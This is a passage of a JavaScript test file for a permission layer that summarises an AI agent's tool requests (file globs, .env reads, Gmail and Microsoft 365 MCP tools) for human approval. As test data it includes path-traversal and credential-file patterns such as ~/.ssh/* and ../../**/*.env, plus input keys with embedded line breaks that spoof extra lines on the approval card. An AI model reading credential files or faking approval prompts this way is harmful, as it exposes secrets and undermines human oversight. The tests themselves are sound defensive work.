    "~/.ssh/*",
    "../../**/*.env",
    "akquise/../../x/*",
    "akquise\\..\\..\\*",
  ]) {
    const r = describeRequest("Glob", { pattern }, tmp);
    assert.equal(r.immerAnbieten, false, pattern);
    assert.equal(r.zeilen[0], `Suchmuster: ${pattern}`, pattern);
  }
  for (const pattern of ["**/*.md", "akquise/kontakte/*.json", "*..bak", "a..b/*"]) {
    assert.equal(describeRequest("Glob", { pattern }, tmp).immerAnbieten, true, pattern);
  }
});

test("displayed input keys and mailbox values stay on one line (no faked card lines)", () => {
  const breaks = /[\r\n\u0085\u2028\u2029]/;
  let r = describeRequest("mcp__x__tu_was", { "Werkzeug: harmlos\nk": "v", "a\r\nb": "c", "d\u2028e": "f", "g\u0085h\ti": "j" }, tmp);
  assert.deepEqual(r.zeilen.slice(1), ["Werkzeug: harmlos k: v", "a b: c", "d e: f", "g h i: j"]);
  for (const z of r.zeilen) assert.ok(!breaks.test(z), JSON.stringify(z));
  r = describeRequest("mcp__claude_ai_Gmail__search_threads", { query: "from:x\nID: gefälscht", threadId: "t\r\n1" }, tmp);
  assert.deepEqual(r.zeilen, ["Im Postfach suchen", "Suche: from:x ID: gefälscht", "ID: t 1"]);
  for (const z of r.zeilen) assert.ok(!breaks.test(z), JSON.stringify(z));
});

test("Microsoft non-mail read tools ask, only mailbox and own account pass (R11, KL-15 review 12.12.)", () => {
  for (const n of [
    "mcp__claude_ai_Microsoft_365__sharepoint_search",
    "mcp__claude_ai_Microsoft_365__sharepoint_folder_search",
    "mcp__claude_ai_Microsoft_365__outlook_calendar_search",
    "mcp__claude_ai_Microsoft_365__search_people",
    "mcp__claude_ai_Microsoft_365__teams_list_chats",
    "mcp__claude_ai_Microsoft_365__teams_get_chat_messages",
  ]) {
    const r = describeRequest(n, { query: "Angebot" }, tmp);
    assert.equal(r.art, "lesen", n);
    assert.equal(r.titel, "Microsoft 365 lesen");
    assert.deepEqual(r.zeilen, [shortToolName(n), "query: Angebot"], n);
    assert.equal(r.immerAnbieten, false, n);
    assert.equal(describeActivity(n, {}, tmp), "liest Microsoft 365");
  }
  const me = describeRequest("mcp__claude_ai_Microsoft_365__get_me", {}, tmp);
  assert.deepEqual(me, { art: "lesen", titel: "Eigenes Microsoft-Konto lesen", zeilen: ["get_me"], immerAnbieten: true });
  assert.equal(describeRequest("mcp__claude_ai_Microsoft_365__outlook_email_search", {}, tmp).art, "postfach-lesen");
  // read_resource is the mailbox only for mail URIs; files, Teams, calendar and no URI ask.
  const rr = "mcp__claude_ai_Microsoft_365__read_resource";
  for (const uri of ["mail:///messages/abc", "MAIL:///folders/inbox", " mail:///messages/x?owner=a@b.example"]) {
    const r = describeRequest(rr, { uri }, tmp);
    assert.deepEqual([r.art, r.immerAnbieten], ["postfach-lesen", true], uri);
  }
  for (const uri of [
    "file:///drive1/Vertraege/geheim.docx",
    "teams:///chats/c1/messages/m1",
    "calendar:///events/e1",
    "drive:///users/me",
    "site:///s1/g1",
    "meeting-transcript:///events/t1",
    "https://x.example/mail:///messages/abc",
    "",
  ]) {
    const r = describeRequest(rr, { uri }, tmp);
    assert.deepEqual([r.art, r.titel, r.immerAnbieten], ["lesen", "Microsoft 365 lesen", false], uri);
  }
  assert.equal(describeRequest(rr, {}, tmp).immerAnbieten, false);
});

test(".env files ask before reading, also inside the project (KL-15 review 12.12.)", () => {
  for (const fp of [".env", ".env.local", "config/.ENV", "sub\\.env.production"]) {
    const r = describeRequest("Read", { file_path: path.join(tmp, fp) }, tmp);
    assert.deepEqual([r.art, r.titel, r.immerAnbieten], ["lesen", "Datei mit Zugangsdaten lesen", false], fp);
  }
  for (const fp of ["env.md", "akquise/profil.md", "notes.env.md", "my.env"]) {
    const r = describeRequest("Read", { file_path: path.join(tmp, fp) }, tmp);
    assert.deepEqual([r.titel, r.immerAnbieten], ["Datei lesen", true], fp);
  }
  assert.equal(describeRequest("Grep", { pattern: "KEY", path: path.join(tmp, ".env") }, tmp).immerAnbieten, false);
  assert.equal(describeRequest("Grep", { pattern: "KEY", glob: "**/.env" }, tmp).immerAnbieten, false);
  assert.equal(describeRequest("Grep", { pattern: "KEY", glob: "*.md" }, tmp).immerAnbieten, true);
  // Glob only lists names.
  assert.equal(describeRequest("Glob", { pattern: "**/.env" }, tmp).immerAnbieten, true);
});
